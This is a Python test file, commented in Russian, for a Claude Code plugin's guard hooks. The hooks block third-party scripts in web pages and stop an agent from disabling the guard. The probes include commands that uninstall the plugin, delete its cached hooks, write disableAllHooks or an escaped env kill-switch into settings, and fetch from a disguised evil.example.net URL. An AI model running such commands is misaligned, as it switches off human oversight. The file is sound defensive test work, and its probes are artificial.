"""Корпус проб ревью №4 PR #8 (8573ebf): исправленные находки хуков не возвращаются.

Формат и проект — как в test_review_corpus (круги 1–3, его счётчики не трогаем): проба —
(пункт отчёта, хук, инструмент, вход, ожидаемое решение, описание) и подготовка проекта.
{proj} и {out} в команде и пути — корень проекта и каталог вне его (он же HOME). Здесь же
проверки времени: хук на тяжёлом входе укладывается в бюджет и отвечает (ask или, если команду
не разобрать защите настроек, отказ), а не молчит.
"""

import json
import os
import subprocess
import sys
import tempfile
import time
import unittest
from pathlib import Path
from typing import NamedTuple
from unittest import mock

sys.path.insert(0, str(Path(__file__).resolve().parent))
from hook_testcase import HookTestCase, PLUGIN_ROOT, load_hook, verdict  # noqa: E402
from test_review_corpus import CFG, JQ, SCRIPT, layout, put_files  # noqa: E402

TPG, PMG, BOTH = "third_party_guard", "package_manager_guard", "оба"
MODULES = {TPG: load_hook(TPG), PMG: load_hook(PMG)}
CDN = "https://cdn.example.com/a.js"
DISABLE = '{"disableAllHooks": true}'
CACHE = "~/.claude/plugins/cache/darkezar/review-kit/0.10.2"


class Probe(NamedTuple):
    item: int         # пункт отчёта ревью №4
    hook: str
    tool: str         # Bash, Write или Edit
    value: object     # команда; (путь, текст) для Write; (путь, было, стало) для Edit
    expected: str     # deny, ask или allow
    title: str
    setup: dict       # files/outside — файлы в проекте и вне его, cwd


PROBES = []


def bash(item, hook, expected, title, *commands, **setup):
    PROBES.extend(Probe(item, hook, "Bash", command, expected, title, setup) for command in commands)


def write(item, hook, expected, title, path, content, **setup):
    PROBES.append(Probe(item, hook, "Write", (path, content), expected, title, setup))


def many(pattern, count, content=""):
    return {pattern.format(i): content for i in range(count)}


SETTINGS_SOURCES = {"dis.json": DISABLE, "ok.json": '{"model": "x"}'}

# ---------- ВАЖНО ----------

bash(1, TPG, "deny", "п. 1: выключение плагина командой claude",
     "claude plugin disable review-kit", "claude plugin uninstall review-kit@darkezar",
     "claude plugin disable --all", "claude plugins disable review-kit")
bash(1, TPG, "allow", "п. 1: чужой плагин и включение — можно",
     "claude plugin disable other@darkezar", "claude plugin enable review-kit@darkezar")
bash(1, TPG, "deny", "п. 1: запись настроек с содержимым из файла",
     "cat {out}/dis.json > .claude/settings.json", "tee .claude/settings.json < {out}/dis.json",
     "sed -i 's/{}/{\"disableAllHooks\": true}/' .claude/settings.json", outside=SETTINGS_SOURCES)
bash(1, TPG, "deny", "п. 1: запись настроек, содержимое которой не видно",
     "git show HEAD:x > .claude/settings.json", "curl -o .claude/settings.json https://example.com/s",
     "sed -i -f /tmp/x.sed .claude/settings.json")
bash(1, TPG, "allow", "п. 1: копия безобидного файла в настройки", "cat {out}/ok.json > .claude/settings.json",
     outside=SETTINGS_SOURCES)
bash(1, TPG, "deny", "п. 1: правка и удаление установленного review-kit",
     f"rm -rf {CACHE}", f"echo x > {CACHE}/hooks/third_party_guard.py", "cd ~/.claude/plugins/cache && rm -rf darkezar",
     "sed -i 's/a/b/' ~/.claude/plugins/installed_plugins.json")
write(1, TPG, "deny", "п. 1: Write в установленный review-kit",
      "{out}/.claude/plugins/cache/darkezar/review-kit/0.10.2/hooks/third_party_guard.py", "pass\n")
bash(1, TPG, "allow", "п. 1: чтение и запуск установленного review-kit",
     f"cp -r {CACHE} /tmp/rk-copy", f"python3 {CACHE}/hooks/third_party_guard.py < /dev/null",
     "ls ~/.claude/plugins/cache")

bash(2, TPG, "deny", "п. 2: копия из другого git-репозитория проверяется", "cp {out}/other/index.html public/",
     outside={"other/.git/HEAD": "", "other/index.html": SCRIPT})
bash(2, TPG, "ask", "п. 2: копия из репозитория, который клонирует эта же команда",
     "git clone {out}/other y && cp y/index.html public/", outside={"other/.git/HEAD": "", "other/index.html": SCRIPT})

bash(3, TPG, "ask", "п. 3: sed -z построчно не моделируется",
     f"sed -z -i 's#/a.js#{CDN}#' public/index.html", files={"public/index.html": '<script src="/a.js"></script>\n'})
bash(3, TPG, "ask", "п. 3: замена с чужим адресом не совпала: файл меняется раньше в команде",
     f"git checkout public/n.html && sed -i 's#<p>q</p>#<script src=\"{CDN}\"></script>#' public/n.html",
     f"cp public/tpl.html public/n.html && sed -i 's#/a.js#{CDN}#' public/n.html",
     files={"public/n.html": "<p>z</p>\n", "public/tpl.html": '<script src="/a.js"></script>\n'})

bash(4, TPG, "allow", "п. 4: слова review-kit и settings вне записи настроек",
     "git commit -am 'review-kit: settings, disableAllHooks false'",
     "git add README.md && gh pr create --draft --title 'review-kit settings' --body 'disableAllHooks'",
     "sed -i 's/review-kit/x/' README.md && echo settings",
     "cp {out}/ok.json .claude/settings.local.json", outside=SETTINGS_SOURCES)
bash(4, TPG, "deny", "п. 4: настройки из файла, который создаёт эта же команда",
     "jq '.model=\"x\"' .claude/settings.json > /tmp/s && mv /tmp/s .claude/settings.json")
bash(4, TPG, "deny", "п. 4: значение переменной в настройках не видно", "printf '%s' \"$X\" > .claude/settings.json")
bash(4, TPG, "allow", "п. 4: heredoc в настройки проверяется как JSON",
     "cat > .claude/settings.json <<'EOF'\n{\"enabledPlugins\": {\"review-kit@x\": true, \"other@y\": false}}\nEOF")
bash(4, TPG, "deny", "п. 4: источник копии в настройки проверяется по содержимому",
     "cp {out}/dis.json .claude/settings.local.json", "cd .claude && echo '{\"disableAllHooks\": true}' > settings.json",
     "jq '.disableAllHooks=true' .claude/settings.json > /tmp/s && mv /tmp/s .claude/settings.json",
     outside=SETTINGS_SOURCES)

PROJECT_TREE = {**many("src/components/c{}.vue", 70, "<p>x</p>"), **many("node_modules/pkg/doc{}.html", 70, SCRIPT),
                **many("vendor/acme/widget/views/v{}.html", 70, SCRIPT)}
bash(5, TPG, "allow", "п. 5: обычные копии внутри проекта и на другой хост",
     "rsync -az ./ deploy@host.example.com:/var/www/", "cp -r src src_backup", "mv src/components src/ui",
     "mv node_modules nm_old", "cp -r vendor vendor.bak", files=PROJECT_TREE)

bash(6, TPG, "allow", "п. 6: цели вне проекта не проверяются",
     "curl -o /tmp/page.html https://www.example.com/", "wget -O /tmp/p.html https://www.example.com/",
     "cp {out}/cdn.html ~/notes/x.html", "cd /tmp && curl -O https://www.example.com/index.html",
     outside={"cdn.html": SCRIPT, "notes/.keep": ""})
bash(6, TPG, "ask", "п. 6: страница в проекте — по-прежнему ask", "curl -o public/index.html https://www.example.com/")

bash(7, TPG, "allow", "п. 7: маска копирует не веб-файлы",
     "cp {out}/photos/*.png public/img/", "cp {out}/photos/*.jpg public/img/",
     outside={**many("photos/p{}.png", 80, "x"), "photos/big.jpg": "x" * 1_100_000})

bash(10, TPG, "allow", "п. 10: маска в sed -i раскрывается",
     "sed -i 's/x/y/' public/*.html", "sed -i 's/x/y/' resources/views/*.blade.php",
     files={"public/a.html": "<p>x</p>\n", "public/b.html": "<p>x</p>\n", "resources/views/a.blade.php": "x\n"})
bash(10, TPG, "deny", "п. 10: маска в sed -i с чужим адресом",
     f"sed -i 's#<p>x</p>#<script src=\"{CDN}\"></script>#' public/*.html", files={"public/a.html": "<p>x</p>\n"})

# ---------- ПРЕДЛОЖЕНИЯ ----------

bash(11, TPG, "allow", "п. 11: .claude без файла исключений",
     "git restore --staged .claude/settings.json", "git restore .claude/commands/foo.md",
     "cp -r .claude {out}/backup", "cd ~/.claude && cp settings.json settings.json.bak")
bash(11, TPG, "deny", "п. 11: восстановление настроек — содержимое не видно", "git checkout main -- .claude/settings.json")

bash(12, PMG, "deny", "п. 12: известные подстановки с 2>/dev/null, -C ., realpath, cd && pwd",
     f'cd "$(git rev-parse --show-toplevel 2>/dev/null)/public/js" && curl -LO {JQ}',
     f"cd $(git -C . rev-parse --show-toplevel) && cd public/js && curl -LO {JQ}",
     f'cd "$(realpath .)/public/js" && curl -LO {JQ}', f'cd "$(cd public && pwd)/js" && curl -LO {JQ}')
bash(13, PMG, "deny", "п. 13: $OLDPWD после cd - указывает в неизвестный каталог",
     f'cd "$(mktemp -d)" && wget {JQ} -O jq.js && cd - && cp "$OLDPWD"/jq.js public/js/')
write(14, TPG, "deny", "п. 14: переключатель в env через \\u-экранирование", ".claude/settings.json",
      '{"env": {"THIRD\\u005fPARTY_GUARD": "off"}}')
bash(14, TPG, "deny", "п. 14: то же через echo в Bash",
     "echo '{\"env\": {\"THIRD\\u005fPARTY_GUARD\": \"off\"}}' > .claude/settings.json")
bash(16, PMG, "deny", "п. 16: http://localhost\\@… для curl — чужой хост",
     "curl -o public/js/x.js 'http://localhost\\@evil.example.net/x.js'")
bash(17, TPG, "allow", "п. 17: цикл чтения и git add/commit файла исключений",
     f"jq -r '.allow_hosts[]' {CFG} | while read h; do echo \"$h\"; done", f"git add -- {CFG}",
     f"git commit -m x -- {CFG}")
write(19, TPG, "allow", "п. 19: закомментировать существующее подключение", "page.html", f"<!-- {SCRIPT} -->\n",
      files={"page.html": SCRIPT + "\n"})
write(20, TPG, "allow", "п. 20: адрес API из частей в серверном коде", "server/api.js",
      "const api = 'https://' + process.env.API_HOST + '/v1';\n")
write(20, TPG, "ask", "п. 20: адрес из частей в контексте загрузки", "src/loader.js",
      "s.src = 'https://' + host + '/a.js';\n")
bash(21, TPG, "ask", "п. 21: источник копии из $( ) без кавычек", "cp $(ls) public/x.html")
write(22, TPG, "allow", "п. 22: Write поверх файла больше 1 МБ", "public/big.html", "<p>y</p>\n",
      files={"public/big.html": "<p>x</p>\n" * 130_000})
bash(22, TPG, "allow", "п. 22: cp /dev/null в страницу", "cp /dev/null public/x.html")
bash(23, TPG, "deny", "п. 23: BSD sed -i ''", f"sed -i '' 's#/a.js#{CDN}#' public/index.html",
     files={"public/index.html": '<script src="/a.js"></script>\n'})


class GuardReview4CorpusTest(HookTestCase):
    def decision(self, hook, item, project, outside):
        self.guard = MODULES[hook]
        env = {"CLAUDE_PROJECT_DIR": project, "HOME": outside}
        cwd = os.path.join(project, item.setup.get("cwd", ""))

        def fill(text):
            return text.replace("{proj}", project).replace("{out}", outside)

        if item.tool == "Bash":
            result = self.bash(fill(item.value), env=env, cwd=cwd)
        else:
            path, *rest = item.value
            tool_input = {"file_path": os.path.join(project, fill(path))}
            if item.tool == "Write":
                tool_input["content"] = rest[0]
            else:
                tool_input["old_string"], tool_input["new_string"] = rest
            result = self.run_hook(item.tool, tool_input, env=env, cwd=cwd)
        if result is None:
            return "allow", ""
        return verdict(result["hookSpecificOutput"])

    def test_round_4_findings_stay_fixed(self):
        for item in PROBES:
            shown = item.value if isinstance(item.value, str) else item.value[0]
            with self.subTest(f"п. {item.item}: {item.title}", hook=item.hook, input=str(shown)[:120]):
                with tempfile.TemporaryDirectory() as project, tempfile.TemporaryDirectory() as outside:
                    project, outside = os.path.realpath(project), os.path.realpath(outside)
                    layout(project)
                    put_files(project, item.setup.get("files"))
                    put_files(outside, item.setup.get("outside"))
                    hooks = (TPG, PMG) if item.hook == BOTH else (item.hook,)
                    got = {hook: self.decision(hook, item, project, outside) for hook in hooks}
                for hook, (decision, reason) in got.items():
                    self.assertEqual(item.expected, decision, f"{hook}: {reason[:300]}")


class GuardTimeBudgetTest(HookTestCase):
    """Тяжёлый вход: настоящий процесс хука укладывается в 5 с (бюджет 2,5 с) и, не успев
    проверить, помечает это агенту (ask), а не молчит (п. 8, 9 и 25)."""

    LIMIT = 5

    def run_timed(self, hook, command):
        payload = json.dumps({"tool_name": "Bash", "tool_input": {"command": command}, "cwd": self.cwd}).encode()
        started = time.monotonic()
        result = subprocess.run([sys.executable, str(PLUGIN_ROOT / "hooks" / f"{hook}.py")], input=payload,
                                capture_output=True, timeout=10, env={**os.environ, **self.environment()},
                                cwd=self.outside.name)
        elapsed = time.monotonic() - started
        self.assertEqual(0, result.returncode, result.stderr.decode(errors="replace"))
        output = result.stdout.decode().strip()
        return (verdict(json.loads(output)["hookSpecificOutput"])[0] if output else "allow"), elapsed

    def test_heavy_commands_fit_budget(self):
        outside = Path(self.outside.name)
        (outside / "big").mkdir()
        chunk = 'var a = "x";\n' * 72_000  # 0,93 МБ
        for i in range(64):
            (outside / "big" / f"f{i}.js").write_text(chunk)
        self.put("public/long.html", "a" * 200_000 + "\n")
        self.put("public/a.html", "<p>x</p>\n")
        cases = [
            (f"cp {outside}/big/*.js public/", {"ask"}),
            ("sed -i 's/.*.*.*.*Z/y/' public/long.html", {"ask"}),
            (";".join(f"sed -i s/{i}/b/ public/a.html" for i in range(8000)), {"allow"}),
            (";".join(f"cp {outside}/big/f{i % 64}.js public/{i}.html" for i in range(6000)), {"ask", "deny"}),
            ("cd a && " * 5000 + "echo x > a.html", {"allow"}),
            # Больше MAX_COMMAND: защите настроек такую команду не разобрать — отказ.
            ("echo '" + "<p>x</p>" * 120_000 + "' > public/x.html", {"deny"}),
        ]
        for command, expected in cases:
            for hook in (TPG, PMG):
                with self.subTest(hook=hook, command=command[:60]):
                    decision, elapsed = self.run_timed(hook, command)
                    self.assertLess(elapsed, self.LIMIT)
                    if hook == TPG:
                        self.assertIn(decision, expected)

    def test_budget_overrun_asks(self):
        guard = MODULES[TPG]
        self.guard = guard
        self.put("public/long.html", "a" * 20_000 + "\n")
        with mock.patch.dict(guard.run_hook.__globals__, {"BUDGET_SECONDS": 0.05}):  # модуль каркаса хука
            decision = self.bash("sed -i 's/.*.*.*Z/y/' public/long.html")
        self.assertAsks(decision)
        self.assertIn("не уложился", self.reason(decision))


class GuardModulesTest(HookTestCase):
    """Хуки собраны из модулей рядом (_common, _sed, _settings_guard): они находятся и при
    python3 -I, чужой модуль с тем же именем не подменяет свой, а без модуля хук пропускает с причиной для агента."""

    def run_hook_file(self, hooks, hook, flags=(), cwd=None, env=None):
        payload = json.dumps({"tool_name": "Bash", "cwd": self.cwd, "tool_input": {
            "command": f"echo '{SCRIPT}' > public/x.html; curl -o public/js/x.js {JQ}"}}).encode()
        result = subprocess.run([sys.executable, *flags, str(Path(hooks, f"{hook}.py"))], input=payload,
                                capture_output=True, timeout=10, cwd=cwd or self.outside.name,
                                env={**os.environ, **self.environment(env)})
        self.assertEqual(0, result.returncode, result.stderr.decode(errors="replace"))
        return json.loads(result.stdout)["hookSpecificOutput"]

    def test_modules_are_found_in_isolated_mode_and_not_shadowed(self):
        decoy = Path(self.outside.name)
        for name in ("_common", "_sed", "_settings_guard", "third_party_guard"):
            (decoy / f"{name}.py").write_text("raise SystemExit('decoy')\n")
        for hook in (TPG, PMG):
            for flags in ((), ("-I",)):
                with self.subTest(hook=hook, flags=flags):
                    output = self.run_hook_file(PLUGIN_ROOT / "hooks", hook, flags, env={"PYTHONPATH": str(decoy)})
                    self.assertEqual("deny", output["permissionDecision"])

    def test_missing_module_asks(self):
        with tempfile.TemporaryDirectory() as copy:
            for path in (PLUGIN_ROOT / "hooks").glob("*.py"):
                if path.name != "_common.py":
                    Path(copy, path.name).write_bytes(path.read_bytes())
            for hook in (TPG, PMG):
                with self.subTest(hook=hook):
                    output = self.run_hook_file(copy, hook)
                    self.assertNotIn("permissionDecision", output)
                    self.assertIn("ModuleNotFoundError", output["additionalContext"])


if __name__ == "__main__":
    unittest.main()
